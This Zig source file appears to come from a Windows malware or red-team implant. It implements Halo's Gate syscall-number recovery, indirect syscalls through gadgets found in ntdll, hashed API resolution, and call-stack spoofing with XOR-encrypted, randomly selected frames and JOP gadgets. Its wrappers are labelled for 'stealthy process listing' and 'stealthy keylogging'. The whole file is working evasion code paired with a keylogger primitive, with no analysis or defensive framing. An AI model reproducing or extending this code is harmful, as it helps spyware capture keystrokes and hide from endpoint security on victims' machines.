const std = @import("std");
const root = @import("../root.zig");
const resolver = root.api.resolver;
const dbg = root.common.dbg;
const spoofing = @import("spoofing.zig");
const Gadget = spoofing.Gadget;

pub inline fn read_ssn(func: ?[*]const u8) ?u16 {
    const ptr = func orelse return null;
    // Check for standard syscall stub pattern:
    // mov r10, rcx
    // mov eax, <ssn>
    if (ptr[0] == 0x4C and ptr[1] == 0x8B and ptr[2] == 0xD1 and ptr[3] == 0xB8) {
        return @as(u16, @intCast(ptr[4])) | (@as(u16, @intCast(ptr[5])) << 8);
    } else {
        return null;
    }
}

pub inline fn HalosGate(func_addr: [*]const u8) ?u16 {
    if (read_ssn(func_addr)) |ssn| return ssn;

    const distance: u16 = 32;
    var i: u16 = 1;

    while (i <= 500) : (i += 1) {
        if (read_ssn(func_addr + i * distance)) |ssn| {
            return ssn - i;
        }
        if (read_ssn(func_addr - i * distance)) |ssn| {
            return ssn + i;
        }
    }
    return null;
}

pub inline fn findSyscallGadget(func_addr: [*]const u8) ?usize {
    var i: usize = 0;
    while (i < 50) : (i += 1) {
        if (func_addr[i] == 0x0F and func_addr[i + 1] == 0x05) {
            return @intFromPtr(func_addr + i);
        }
    }
    return null;
}

/// High-level wrapper to call any function via Indirect Syscall with Stack Spoofing
pub inline fn callSyscall(comptime dll_hash: u32, comptime func_hash: u32, args: anytype) usize {
    const addr = resolver.resolveAPI(dll_hash, func_hash) orelse return 0xC0000001; // STATUS_UNSUCCESSFUL
    
    const ssn = HalosGate(@ptrCast(addr)) orelse return 0xC0000002;
    
    const gadget_addr = findSyscallGadget(@ptrCast(addr)) orelse return 0xC0000003;
    
    var syscall_args = [_]usize{0} ** 12;
    inline for (args, 0..) |arg, i| {
        if (i < 12) {
            syscall_args[i] = switch (@typeInfo(@TypeOf(arg))) {
                .pointer, .optional => @intFromPtr(arg),
                .int => @as(usize, @intCast(arg)),
                .@"enum" => @as(usize, @intCast(@intFromEnum(arg))),
                else => @compileError("Unsupported argument type for callSyscall"),
            };
        }
    }

    // 1. Decrypt Pool
    spoofing.xorPool();
    defer spoofing.xorPool(); // Re-encrypt on exit
    
    // 2. Simple LCG PRNG for gadget selection
    // Use the function address as a seed
    var seed: u64 = @intFromPtr(addr);
    const nextRand = struct {
        fn call(s: *u64) u64 {
            s.* = (s.* *% 6364136223846793005) +% 1;
            return s.*;
        }
    }.call;

    // 3. Select 3-7 random frames
    const num_frames = 3 + (nextRand(&seed) % 5);
    var selected_frames: [8]Gadget = undefined;
    
    // Frame 0 is always the syscall gadget (target)
    selected_frames[0] = .{
        .address = gadget_addr,
        .stack_size = 0, // Not used for the target frame in spoofCall assembly logic specifically, but kept for structure
        .nv_reg_save_mask = 0,
        .reserved = 0,
    };

    var i: usize = 1;
    while (i <= num_frames) : (i += 1) {
        const idx = nextRand(&seed) % spoofing.GADGET_POOL_SIZE;
        selected_frames[i] = spoofing.g_spoofer.encrypted_pool[idx];
    }

    // 4. Select random JOP gadget
    const jop_idx = nextRand(&seed) % 4;
    const jop = spoofing.g_spoofer.jop_gadgets[jop_idx];

    // 5. Call spoofCall
    // Note: selected_frames slice should include frame 0 to num_frames
    return spoofing.spoofCall(ssn, jop, &syscall_args, selected_frames[0 .. num_frames + 1]);
}

/// NtQuerySystemInformation wrapper for stealthy process listing
pub fn NtQuerySystemInformation(
    system_info_class: u32,
    system_info: ?*anyopaque,
    system_info_len: u32,
    return_len: ?*u32,
) usize {
    return callSyscall(resolver.H_NTDLL, comptime resolver.additiveHash("NtQuerySystemInformation"), .{
        system_info_class,
        system_info,
        system_info_len,
        return_len,
    });
}

/// NtUserGetAsyncKeyState wrapper for stealthy keylogging
pub fn NtUserGetAsyncKeyState(vKey: i32) usize {
    return callSyscall(resolver.H_WIN32U, comptime resolver.additiveHash("NtUserGetAsyncKeyState"), .{
        vKey,
    });
}
